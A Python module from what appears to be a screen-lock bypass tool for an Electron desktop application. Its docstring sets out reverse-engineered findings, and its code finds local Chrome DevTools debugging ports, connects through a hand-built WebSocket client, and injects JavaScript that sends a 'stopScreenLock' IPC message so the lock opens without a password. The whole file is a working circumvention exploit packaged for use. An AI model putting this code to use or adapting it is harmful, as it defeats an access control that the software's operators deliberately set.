# -*- coding: utf-8 -*-
"""⑥（可选）走 Electron 自己的 IPC 解锁，不需要杀任何东西。

逆向结论：main.js 里
    ipcMain.on("windowMessage", (e,t) => require("./"+t.eventName+".js")(t.data, t.windowName))
且所有窗口 nodeIntegration:true → 任意渲染进程执行
    require('electron').ipcRenderer.send("windowMessage",{eventName:"stopScreenLock",data:true})
即可解锁（不校验密码）。

前提：应用带了远程调试口（--remote-debugging-port）。默认关闭，本模块只做尝试。
"""
import base64
import json
import os
import socket
import struct
import urllib.parse
import urllib.request

from .. import components
from .base import Module

STOP_LOCK_JS = (
    "(function(){try{require('electron').ipcRenderer.send("
    "'windowMessage',{eventName:'stopScreenLock',data:true});return 'sent';}"
    "catch(e){return 'ERR:'+e.message}})()"
)


_LOCAL_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
_MAX_WS_PAYLOAD = 2 * 1024 * 1024


class MiniWS:
    """够用的 WebSocket 客户端（处理剩余缓冲、Ping/Pong、Close 与分帧）。"""

    def __init__(self, host, port, path, timeout=8):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self._buf = bytearray()
        try:
            key = base64.b64encode(os.urandom(16)).decode()
            req = (f"GET {path} HTTP/1.1\r\nHost: {host}:{port}\r\n"
                   "Upgrade: websocket\r\nConnection: Upgrade\r\n"
                   f"Sec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n\r\n")
            self.sock.sendall(req.encode())
            raw = b""
            while b"\r\n\r\n" not in raw:
                chunk = self.sock.recv(4096)
                if not chunk:
                    raise RuntimeError("握手失败")
                raw += chunk
            head, rest = raw.split(b"\r\n\r\n", 1)
            if b"101" not in head.split(b"\r\n", 1)[0]:
                raise RuntimeError("非 101 响应: " + head[:80].decode("latin1"))
            self._buf.extend(rest)
        except Exception:
            self.close()
            raise

    def _send_frame(self, opcode, data: bytes):
        header = bytearray([0x80 | (opcode & 0x0F)])
        n = len(data)
        if n < 126:
            header.append(0x80 | n)
        elif n < 65536:
            header.append(0x80 | 126)
            header += struct.pack(">H", n)
        else:
            header.append(0x80 | 127)
            header += struct.pack(">Q", n)
        mask = os.urandom(4)
        header += mask
        self.sock.sendall(bytes(header) + bytes(b ^ mask[i % 4] for i, b in enumerate(data)))

    def send(self, text):
        self._send_frame(0x1, text.encode())

    def _read_exact(self, n):
        while len(self._buf) < n:
            c = self.sock.recv(max(4096, n - len(self._buf)))
            if not c:
                raise RuntimeError("连接已关闭")
            self._buf.extend(c)
        out = bytes(self._buf[:n])
        del self._buf[:n]
        return out

    def recv(self):
        chunks = bytearray()
        ctrl_seen = 0
        while True:
            h = self._read_exact(2)
            fin = bool(h[0] & 0x80)
            opcode = h[0] & 0x0F
            masked = bool(h[1] & 0x80)
            ln = h[1] & 0x7F
            if ln == 126:
                ln = struct.unpack(">H", self._read_exact(2))[0]
            elif ln == 127:
                ln = struct.unpack(">Q", self._read_exact(8))[0]
            if ln > _MAX_WS_PAYLOAD or len(chunks) + ln > _MAX_WS_PAYLOAD:
                raise RuntimeError(f"WebSocket 帧过大 ({ln} bytes)")
            mask = self._read_exact(4) if masked else b""
            payload = self._read_exact(ln)
            if masked:
                payload = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
            if opcode == 0x9:  # Ping -> Pong
                ctrl_seen += 1
                if ctrl_seen > 32:
                    raise RuntimeError("控制帧过多")
                self._send_frame(0xA, payload)
                continue
            if opcode == 0xA:  # Pong -> ignore
                ctrl_seen += 1
                if ctrl_seen > 32:
                    raise RuntimeError("控制帧过多")
                continue
            if opcode == 0x8:  # Close
                raise RuntimeError("服务端关闭 WebSocket 连接")
            chunks.extend(payload)
            if fin:
                return chunks.decode("utf-8", "ignore")

    def close(self):
        try:
            self.sock.close()
        except Exception:
            pass


def discover_ports(candidates=(9222, 9223, 9229, 8315)):
    alive = []
    for p in candidates:
        try:
            with _LOCAL_OPENER.open(f"http://127.0.0.1:{p}/json/version", timeout=0.6) as r:
                if r.status == 200:
                    alive.append(p)
        except Exception:
            continue
    return alive


def unlock_via_cdp(port):
    with _LOCAL_OPENER.open(f"http://127.0.0.1:{port}/json", timeout=3) as r:
        targets = json.load(r)
    pages = [t for t in targets if t.get("type") == "page" and t.get("webSocketDebuggerUrl")]
    if not pages:
        return False, "没有可用的 page 调试目标"
    pages.sort(key=lambda t: 0 if "screenlock" in (t.get("url", "").lower()) else 1)
    t = pages[0]
    parsed = urllib.parse.urlparse(t["webSocketDebuggerUrl"])
    ws_path = parsed.path + (f"?{parsed.query}" if parsed.query else "")
    ws = MiniWS(parsed.hostname or "127.0.0.1", parsed.port or port, ws_path)
    try:
        ws.send(json.dumps({"id": 1, "method": "Runtime.evaluate",
                            "params": {"expression": STOP_LOCK_JS, "returnByValue": True}}))
        for _ in range(15):
            reply = ws.recv()
            try:
                msg = json.loads(reply)
            except Exception:
                continue
            if msg.get("id") == 1:
                val = msg.get("result", {}).get("result", {}).get("value")
                return (val == "sent"), reply[:300]
        return False, "未收到匹配的 CDP 响应 (id=1)"
    finally:
        ws.close()


class IpcModule(Module):
    name = "Ipc"
    needs_admin = False

    def run(self, ctx):
        if not components.should_handle_ipc(ctx.cfg, force=ctx.force):
            ctx.mark_bypassed("未启用 CDP IPC 解锁（IpcUnlock=0），跳过")
            return True
        if ctx.dry_run:
            ctx.note(f"[dry-run] 尝试 CDP 解锁，候选端口 {discover_ports()}")
            return True

        ports = discover_ports()
        if not ports:
            ctx.note("没有发现调试口（应用未开 --remote-debugging-port），跳过")
            return True
        ok_any = False
        for p in ports:
            try:
                ok, detail = unlock_via_cdp(p)
                ctx.note(f"CDP:{p} -> {ok} {detail}")
                ok_any = ok_any or ok
            except Exception as e:  # noqa: BLE001
                ctx.note(f"CDP:{p} 异常 {type(e).__name__}: {e}")
        return ok_any
